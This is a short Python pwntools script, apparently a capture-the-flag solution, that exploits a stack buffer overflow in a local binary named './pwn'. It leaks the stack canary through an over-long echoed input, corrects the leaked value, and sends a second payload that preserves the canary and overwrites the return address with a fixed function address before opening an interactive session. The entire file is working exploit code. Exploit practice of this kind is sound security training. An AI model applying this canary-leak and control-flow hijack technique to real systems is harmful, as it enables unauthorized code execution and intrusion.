from pwn import*

p=process('./pwn')


payload=b'a'*100

p.sendline(payload)

p.recvuntil('a'*100)

canary=p.recv(4)

canary=canary.ljust(4,b'\x00')

canary=u32(canary)-0xa

payload=b'a'*100+p32(canary)+b'a'*12+p32(0x080485A6)

p.sendline(payload)

p.interactive()



